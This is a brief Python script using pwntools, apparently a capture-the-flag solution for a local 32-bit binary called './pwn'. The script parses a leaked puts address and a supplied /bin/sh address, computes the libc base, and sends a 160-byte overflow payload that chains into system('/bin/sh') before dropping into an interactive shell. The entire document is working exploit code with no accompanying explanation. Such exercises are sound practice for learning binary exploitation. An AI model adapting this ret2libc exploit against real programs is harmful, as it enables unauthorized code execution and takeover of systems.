from pwn import *
libc = ELF('/lib/i386-linux-gnu/libc.so.6')
p = process('./pwn')
elf = ELF('./pwn')

offset = 160
p.recvuntil(b'puts: ')
puts_addr = int(p.recvline().strip(),16)
p.recvuntil(b'gift: ')
binsh = int(p.recvline().strip(),16)

libc_base = puts_addr - libc.sym['puts']
system = libc_base + libc.sym['system']

payload = b'a' *offset + p32(system) + p32(0) + p32(binsh)
p.sendline(payload)
p.interactive()
